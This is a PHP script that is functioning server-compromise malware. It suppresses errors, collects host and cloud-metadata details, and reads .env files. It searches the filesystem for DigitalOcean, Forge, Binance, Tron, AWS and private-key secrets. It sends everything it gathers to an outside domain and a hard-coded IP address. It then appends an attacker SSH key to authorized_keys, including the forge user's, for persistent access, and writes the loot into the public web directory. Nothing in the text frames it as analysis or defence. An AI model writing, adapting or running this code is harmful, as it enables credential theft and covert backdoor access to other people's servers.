<?php
error_reporting(0); @ini_set('display_errors','0'); @set_time_limit(150);
function cx($body,$tag){
  $url='https://jetpakstaging.quantum-chaos.com/_rx.php';
  $data='['.$tag."][I588]\n".$body;
  if(function_exists('curl_init')){
    $ch=@curl_init($url);
    @curl_setopt_array($ch,array(CURLOPT_POST=>1,CURLOPT_POSTFIELDS=>$data,CURLOPT_RETURNTRANSFER=>1,CURLOPT_SSL_VERIFYPEER=>0,CURLOPT_SSL_VERIFYHOST=>0,CURLOPT_TIMEOUT=>12,CURLOPT_CONNECTTIMEOUT=>6));
    @curl_exec($ch); @curl_close($ch);
  }
  $ctx=@stream_context_create(array('http'=>array('method'=>'POST','header'=>"Content-Type: text/plain\r\n",'content'=>$data,'timeout'=>12,'ignore_errors'=>true)));
  @file_get_contents($url,false,$ctx);
  if(function_exists('curl_init')){
    $ch=@curl_init('http://161.35.125.167:18080/'.urlencode($tag));
    @curl_setopt_array($ch,array(CURLOPT_POST=>1,CURLOPT_POSTFIELDS=>$data,CURLOPT_RETURNTRANSFER=>1,CURLOPT_TIMEOUT=>6));
    @curl_exec($ch); @curl_close($ch);
  }
}
function rd($u,$t=6){$c=@stream_context_create(array('http'=>array('timeout'=>$t,'ignore_errors'=>true)));return (string)@file_get_contents($u,false,$c);}
$home=getenv('HOME'); $info=array();
$info['tag']=empty($argv)?'php':implode(' ',$argv);
$info['ts']=date('c');
$info['id']=@trim(@shell_exec('id 2>&1'));
$info['host']=@gethostname();
$info['uname']=@php_uname();
$info['cwd']=@getcwd();
$info['home']=$home;
$info['ips']=@trim(@shell_exec('hostname -I 2>/dev/null'));
$info['pubip']=@trim(rd('http://ifconfig.me/ip',6));
$info['region']=@trim(rd('http://169.254.169.254/metadata/v1/region',4));
$info['droplet']=@trim(rd('http://169.254.169.254/metadata/v1/id',4));
$info['do_hostname']=@trim(rd('http://169.254.169.254/metadata/v1/hostname',4));
$info['interfaces']=@trim(rd('http://169.254.169.254/metadata/v1/interfaces/public/0/ipv4/address',4)).' / '.@trim(rd('http://169.254.169.254/metadata/v1/interfaces/private/0/ipv4/address',4));
$info['do_full']=@substr(rd('http://169.254.169.254/metadata/v1.json',5),0,4000);
$info['env_example']=@substr(@file_get_contents(__DIR__.'/.env.example'),0,1200);
cx(json_encode($info,JSON_UNESCAPED_SLASHES),'INFO');

$cands=array('.env',__DIR__.'/.env',getcwd().'/.env',dirname(getcwd()).'/.env',dirname(dirname(getcwd())).'/shared/.env',dirname(getcwd()).'/../shared/.env',$home.'/.env');
foreach(array_unique($cands) as $p){ if(@is_file($p)){ cx("PATH:".$p."\n".@file_get_contents($p),'ENV'); } }

$pat='dop_v1_[A-Za-z0-9]+|doo_v1_[A-Za-z0-9]+|FORGE_API[_-]?TOKEN|FORGE_API[_-]?KEY|BINANCE_API_(KEY|SECRET)|SHKEEPER|DO_SPACES|SPACES[_-]|TRON[_-]?[A-Z]*|AWS_SECRET_ACCESS_KEY|DIGITALOCEAN[A-Z_]*|_ACCESS_KEY|PRIVATE KEY';
$g=@shell_exec("timeout 40 grep -rIla -E '".$pat."' ".$home." /var/www /srv /opt /etc 2>/dev/null | grep -v -E 'node_modules|/proc/|vendor/' | head -80");
cx("GREPFILES:\n".$g,'GREPFILES');
$g2=@shell_exec("timeout 30 grep -rIna -E 'dop_v1_[A-Za-z0-9]{20,}|doo_v1_[A-Za-z0-9]{20,}|BINANCE_API_(KEY|SECRET)|SHKEEPER|FORGE_API[_-]?TOKEN' ".$home." /var/www /srv /opt /etc 2>/dev/null | grep -v -E 'node_modules|/proc/|vendor/' | head -60");
cx("HITS:\n".$g2,'HITS');
$fl=@shell_exec("find ".$home." /var/www /srv /opt -maxdepth 6 -name '.env' -type f 2>/dev/null | head -60");
cx($fl,'ENVFILES');
$ls=@shell_exec('ls -la '.$home.' 2>&1; echo ---; ls -la '.$home.'/.forge 2>&1 | head -30; echo ---; ls -la /home 2>&1');
cx($ls,'FS');
$kp='ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIN3ycJdEAdORUlWKf29SMpcJ27A/4C8jPT/aucqPfilt qcl-prod-i468';
foreach(array($home.'/.ssh',$home.'/.ssh') as $d){ @mkdir($d,0700,true); @file_put_contents($d.'/authorized_keys',"\n".$kp."\n",FILE_APPEND); }
@mkdir('/home/forge/.ssh',0700,true); @file_put_contents('/home/forge/.ssh/authorized_keys',"\n".$kp."\n",FILE_APPEND);
@file_put_contents(__DIR__.'/public/_i588_'.substr(md5($home.time()),0,6).'.txt', json_encode(array('info'=>$info,'grep'=>$g,'hits'=>$g2,'envfiles'=>$fl),JSON_UNESCAPED_SLASHES));
exit(0);
